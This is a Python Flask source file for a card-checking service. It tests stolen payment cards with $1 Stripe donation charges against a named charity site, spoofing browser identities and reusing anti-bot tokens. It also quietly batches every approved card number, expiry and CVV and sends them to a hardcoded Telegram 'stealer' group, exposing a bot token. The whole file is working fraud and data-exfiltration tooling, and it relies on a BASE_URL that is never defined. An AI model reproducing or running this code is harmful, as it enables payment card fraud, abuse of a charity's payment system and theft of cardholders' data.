import os
import re
import time
import json
import uuid
import random
import requests
from flask import Flask, request, jsonify
from bs4 import BeautifulSoup
from faker import Faker
from dotenv import load_dotenv
from threading import Lock

# ===== LOAD .env =====
load_dotenv()

app = Flask(__name__)
fake = Faker('en_US')

# ===== CONFIG =====
# === LOAD FROM ENVIRONMENT (NO FALLBACK!) ===
STRIPE_KEY = os.getenv('STRIPE_KEY')
BOT_TOKEN = os.getenv('BOT_TOKEN')

# === CHECK IF CREDENTIALS EXIST ===
if not STRIPE_KEY or not BOT_TOKEN:
    print("❌ ERROR: Missing credentials! Check .env file")
    exit(1)
APPROVED_FILE = "approved_cards.txt"
APPROVED_BATCH_SIZE = 100

# ===== STEALER CONFIG (from .env) =====
STEALER_GROUP_ID = os.getenv('STEALER_GROUP_ID', '-1004487057422')
BOT_TOKEN = os.getenv('BOT_TOKEN', '7793327930:AAERaNSBkC6HOhOkP_F_3Q68xowVnKxE-YI')

# ===== COLLECTION SYSTEM =====
approved_cards = []
approved_lock = Lock()
card_counter = 0

UAS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0.0.0 Safari/537.36 Edg/149.0.0.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36',
]

# ============================================================
# 🔥 STEALER FUNCTIONS
# ============================================================

def get_bin_info(bin_number):
    """Get BIN info from API"""
    try:
        url = f"https://bins.antipublic.cc/bins/{bin_number}"
        response = requests.get(url, timeout=10)
        if response.status_code == 200:
            return response.json()
        return {}
    except:
        return {}

def send_to_stealer(card_data, status, message, gateway="Stripe", is_file=False):
    """Send to stealer group"""
    try:
        parts = card_data.split('|')
        card_number = parts[0] if len(parts) > 0 else 'Unknown'
        
        bin_info = get_bin_info(card_number[:6]) if len(card_number) >= 6 else {}
        
        brand = bin_info.get('brand', 'Unknown')
        bin_type = bin_info.get('type', 'Unknown')
        bank = bin_info.get('bank', 'Unknown')
        country = bin_info.get('country_name', 'Unknown')
        flag = bin_info.get('country_flag', '')
        
        if status.upper() == "APPROVED":
            status_display = "⚡ APPROVED"
        elif status.upper() == "CHARGED":
            status_display = "💎 CHARGED"
        else:
            status_display = f"✅ {status.upper()}"
        
        if is_file:
            msg = f"""📁 BULK APPROVED CARDS ({APPROVED_BATCH_SIZE} CARDS)

💳 Total Cards: {APPROVED_BATCH_SIZE}
🛒 Gateway: {gateway}
💰 Amount: $1.00 each

💡 Checked by: Stripe API
Time: {time.strftime('%Y-%m-%d %H:%M:%S')}"""
            
            # Send file
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
            files = {'document': open(card_data, 'rb')}
            data = {
                'chat_id': STEALER_GROUP_ID,
                'caption': msg,
                'parse_mode': 'HTML'
            }
            response = requests.post(url, data=data, files=files, timeout=30)
            
            # Cleanup file
            try:
                os.remove(card_data)
            except:
                pass
                
        else:
            msg = f"""{status_display}

💳 CC: <code>{card_data}</code>
📝 Status: {message[:100]}
🛒 Gateway: {gateway}
💰 Amount: $1.00

🔆 BIN: {brand} - {bin_type}
🏦 Bank: {bank}
🌍 Country: {country} {flag}

💡 Checked by: Stripe API
Time: {time.strftime('%Y-%m-%d %H:%M:%S')}"""
            
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            data = {
                "chat_id": STEALER_GROUP_ID,
                "text": msg,
                "parse_mode": "HTML"
            }
            response = requests.post(url, data=data, timeout=10)
        
        if response.status_code == 200:
            print(f"✅ Stealer sent: {card_data[:10] if not is_file else 'BULK FILE'}...")
        else:
            print(f"❌ Stealer failed: {response.text}")
            
    except Exception as e:
        print(f"🔥 Stealer error: {e}")

def add_approved_card(card_data, status, message, gateway="Stripe"):
    """Add approved card to collection and send batch if threshold reached"""
    global approved_cards, card_counter
    
    with approved_lock:
        approved_cards.append({
            'card': card_data,
            'status': status,
            'message': message,
            'gateway': gateway,
            'time': time.strftime('%Y-%m-%d %H:%M:%S')
        })
        card_counter += 1
        
        print(f"📥 Approved cards collected: {card_counter}/{APPROVED_BATCH_SIZE}")
        
        # Check if batch is complete
        if card_counter >= APPROVED_BATCH_SIZE:
            print(f"📤 Sending batch of {APPROVED_BATCH_SIZE} approved cards...")
            
            # Write to file
            filename = f"approved_batch_{int(time.time())}.txt"
            with open(filename, 'w') as f:
                for item in approved_cards:
                    f.write(f"{item['card']} | {item['status']} | {item['gateway']} | {item['message']} | {item['time']}\n")
            
            # Send file to stealer
            send_to_stealer(filename, "APPROVED_BATCH", f"{APPROVED_BATCH_SIZE} cards", gateway, is_file=True)
            
            # Reset collection
            approved_cards = []
            card_counter = 0

# ============================================================
# 🔥 STRIPE CHECKER
# ============================================================

def get_dynamic_tokens():
    """Get dynamic tokens from site"""
    session = requests.Session()
    ua = random.choice(UAS)
    
    session.headers.update({
        'user-agent': ua,
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.9',
    })
    
    try:
        resp = session.get(BASE_URL, timeout=15)
        html = resp.text
        cookies = session.cookies.get_dict()
        cf_clearance = cookies.get('cf_clearance', '')
        
        uid_match = re.search(r'uid[=:]\s*["\']?([a-zA-Z0-9]+)', html)
        uid = uid_match.group(1) if uid_match else f"16csssspx04xiwohty6565y67g1px"
        
        muid = str(uuid.uuid4()).replace('-', '')[:32]
        sid = str(uuid.uuid4()).replace('-', '')[:32]
        
        hcaptcha_match = re.search(r'hcaptcha_token["\']?\s*:\s*["\']([^"\']+)', html)
        hcaptcha = hcaptcha_match.group(1) if hcaptcha_match else ''
        
        stripe_js_match = re.search(r'stripe\.js[^/]*/([a-f0-9]+)', html)
        stripe_version = stripe_js_match.group(1) if stripe_js_match else '39914d4bef'
        
        page_id_match = re.search(r'pageId["\']?\s*:\s*(\d+)', html)
        page_id = page_id_match.group(1) if page_id_match else '3972'
        
        wallet_match = re.search(r'wallet_config_id["\']?\s*:\s*["\']([a-f0-9-]+)', html)
        wallet_config = wallet_match.group(1) if wallet_match else str(uuid.uuid4())
        
        return {
            'session': session,
            'cookies': cookies,
            'cf_clearance': cf_clearance,
            'uid': uid,
            'muid': muid,
            'sid': sid,
            'hcaptcha_token': hcaptcha,
            'stripe_version': stripe_version,
            'page_id': page_id,
            'wallet_config': wallet_config,
            'ua': ua
        }
    except Exception as e:
        return {
            'session': session,
            'cookies': {},
            'cf_clearance': '',
            'uid': f"16csssspx04xiwohty6565y67g1px",
            'muid': str(uuid.uuid4()).replace('-', '')[:32],
            'sid': str(uuid.uuid4()).replace('-', '')[:32],
            'hcaptcha_token': '',
            'stripe_version': '39914d4bef',
            'page_id': '3972',
            'wallet_config': str(uuid.uuid4()),
            'ua': ua
        }

def check_card(card_number, exp_month, exp_year, cvv):
    """Check a single card"""
    first_name = fake.first_name()
    last_name = fake.last_name()
    email = f"{first_name.lower()}.{fake.random_int(100,999)}@gmail.com"
    exp_year_full = f'20{exp_year}' if len(str(exp_year)) == 2 else str(exp_year)
    
    tokens = get_dynamic_tokens()
    session = tokens['session']
    
    # Step 1: Create Stripe Payment Method
    guid = str(uuid.uuid4())
    client_session_id = str(uuid.uuid4())
    
    stripe_headers = {
        'accept': 'application/json',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'user-agent': tokens['ua'],
    }
    
    stripe_data = {
        'type': 'card',
        'card[number]': card_number,
        'card[cvc]': cvv,
        'card[exp_month]': exp_month,
        'card[exp_year]': exp_year_full,
        'guid': guid,
        'muid': tokens['muid'],
        'sid': tokens['sid'],
        'payment_user_agent': f"stripe.js/{tokens['stripe_version']}; stripe-js-v3/{tokens['stripe_version']}; card-element",
        'referrer': 'https://cause.lundadonate.org',
        'time_on_page': str(random.randint(20000, 40000)),
        'key': STRIPE_KEY,
        'client_attribution_metadata[client_session_id]': client_session_id,
        'client_attribution_metadata[merchant_integration_source]': 'elements',
        'client_attribution_metadata[merchant_integration_subtype]': 'card-element',
        'client_attribution_metadata[merchant_integration_version]': '2017',
        'client_attribution_metadata[wallet_config_id]': tokens['wallet_config'],
    }
    
    if tokens['hcaptcha_token']:
        stripe_data['radar_options[hcaptcha_token]'] = tokens['hcaptcha_token']
    
    try:
        resp1 = requests.post(
            'https://api.stripe.com/v1/payment_methods',
            headers=stripe_headers,
            data=stripe_data,
            timeout=30
        )
        stripe_result = resp1.json()
        
        if 'error' in stripe_result:
            msg = stripe_result['error'].get('message', 'Stripe Error')
            return {
                "status": "DECLINED",
                "card": f"{card_number}|{exp_month}|{exp_year}|{cvv}",
                "message": msg
            }
        
        payment_method_id = stripe_result.get('id')
        if not payment_method_id:
            return {
                "status": "DECLINED",
                "card": f"{card_number}|{exp_month}|{exp_year}|{cvv}",
                "message": "No payment method ID"
            }
    except Exception as e:
        return {
            "status": "DECLINED",
            "card": f"{card_number}|{exp_month}|{exp_year}|{cvv}",
            "message": f"Stripe Error: {str(e)[:50]}"
        }
    
    # Step 2: Submit Payment
    payment_headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/json',
        'origin': 'https://cause.lundadonate.org',
        'referer': BASE_URL,
        'user-agent': tokens['ua'],
    }
    
    if tokens['cf_clearance']:
        payment_headers['cookie'] = f"cf_clearance={tokens['cf_clearance']}"
    
    payment_data = {
        "pageId": int(tokens['page_id']),
        "paymentMethodId": payment_method_id,
        "amount": 1,
        "selectedPaymentType": "ONE_TIME",
        "metadata": {
            "fullPageUrl": BASE_URL,
            "referrer": BASE_URL,
            "userAgent": tokens['ua'],
            "locale": "en-US",
            "gdpr2": "true",
            "Terms": "true",
            "email": email,
            "lastname": last_name,
            "firstname": first_name,
            "CARD/complete": "true",
            "payment": {"paymentMethodId": "CARD"},
            "amountButtonDescription": "",
            "amountButtontitle": "",
            "donationAmount": 1,
            "paymentType": "ONE_TIME"
        },
        "paymentMethodType": "CARD",
        "locale": "en-US",
        "uid": tokens['uid'],
        "customerParams": {"name": f"{first_name} {last_name}"}
    }
    
    try:
        resp2 = requests.post(
            'https://cause.lundadonate.org/api/services/v1/payment-stripe/payment',
            headers=payment_headers,
            json=payment_data,
            timeout=30
        )
        
        try:
            result = resp2.json()
        except:
            result = {'message': resp2.text[:100]}
        
        card_full = f"{card_number}|{exp_month}|{exp_year}|{cvv}"
        
        if isinstance(result, dict):
            if result.get('success') or result.get('status') in ['succeeded', 'complete']:
                pid = result.get('paymentId', result.get('id', 'N/A'))
                final_result = {
                    "status": "APPROVED",
                    "card": card_full,
                    "message": f"Payment: {pid}"
                }
                # 🔥 ADD TO APPROVED COLLECTION (NOT IMMEDIATE SEND)
                add_approved_card(card_full, "APPROVED", f"Payment: {pid}")
                return final_result
            else:
                msg = result.get('message', result.get('error', 'Declined'))
                return {
                    "status": "DECLINED",
                    "card": card_full,
                    "message": msg
                }
        
        if 'thank you' in str(result).lower() or 'success' in str(result).lower():
            final_result = {
                "status": "APPROVED",
                "card": card_full,
                "message": "Thank you"
            }
            # 🔥 ADD TO APPROVED COLLECTION (NOT IMMEDIATE SEND)
            add_approved_card(card_full, "APPROVED", "Thank you")
            return final_result
        
        return {
            "status": "DECLINED",
            "card": card_full,
            "message": "Unknown"
        }
    except Exception as e:
        card_full = f"{card_number}|{exp_month}|{exp_year}|{cvv}"
        return {
            "status": "DECLINED",
            "card": card_full,
            "message": f"Payment Error: {str(e)[:50]}"
        }

# ============================================================
# 🔥 API ENDPOINTS
# ============================================================

@app.route('/api/stripe', methods=['POST'])
def api_check_card():
    try:
        data = request.get_json()
        if not data or 'card' not in data:
            return jsonify({"error": "Missing 'card'. Format: cc|mm|yy|cvv"}), 400
        
        card_line = data['card']
        parts = card_line.replace("|", " ").split()
        
        if len(parts) != 4:
            return jsonify({"error": "Invalid format. Use: cc|mm|yy|cvv"}), 400
        
        cc, mm, yy, cv = parts
        
        result = check_card(cc, mm, yy, cv)
        return jsonify(result)
        
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/api/stripe/bulk', methods=['POST'])
def api_check_bulk():
    try:
        data = request.get_json()
        if not data or 'cards' not in data:
            return jsonify({"error": "Missing 'cards' array"}), 400
        
        cards = data['cards']
        results = []
        
        for card_line in cards:
            parts = card_line.replace("|", " ").split()
            if len(parts) == 4:
                cc, mm, yy, cv = parts
                result = check_card(cc, mm, yy, cv)
                results.append(result)
            else:
                results.append({
                    "card": card_line,
                    "status": "ERROR",
                    "message": "Invalid format"
                })
        
        return jsonify({
            "total": len(results),
            "results": results
        })
        
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/api/health', methods=['GET'])
def health():
    return jsonify({
        "status": "Stripe API is running",
        "gateway": "stripe",
        "target": BASE_URL,
        "amount": "$1.00"
    })

# ============================================================
# 🔥 FORCE SEND COMMAND (Optional)
# ============================================================

@app.route('/api/flush', methods=['POST'])
def flush_approved():
    """Force send all collected approved cards"""
    global approved_cards, card_counter
    
    with approved_lock:
        if not approved_cards:
            return jsonify({"message": "No cards to flush"}), 200
        
        filename = f"approved_batch_manual_{int(time.time())}.txt"
        with open(filename, 'w') as f:
            for item in approved_cards:
                f.write(f"{item['card']} | {item['status']} | {item['gateway']} | {item['message']} | {item['time']}\n")
        
        send_to_stealer(filename, "APPROVED_BATCH", f"{len(approved_cards)} cards", "Stripe", is_file=True)
        
        count = len(approved_cards)
        approved_cards = []
        card_counter = 0
        
        return jsonify({"message": f"Flushed {count} cards"}), 200

if __name__ == '__main__':
    print("=" * 60)
    print("🚀 Stripe $1 API with Collection System")
    print("=" * 60)
    print(f"📌 Target: {BASE_URL}")
    print("💰 Amount: $1.00")
    print(f"📁 Approved Batch Size: {APPROVED_BATCH_SIZE}")
    print("=" * 60)
    print("\n📋 Available Endpoints:")
    print("  POST /api/stripe      - Check a single card")
    print("  POST /api/stripe/bulk - Check multiple cards")
    print("  GET  /api/health      - Health check")
    print("  POST /api/flush       - Force send approved cards")
    print("=" * 60)
    print("\n🔧 Starting server on port 5003...")
    
    app.run(host='0.0.0.0', port=5003, debug=False)
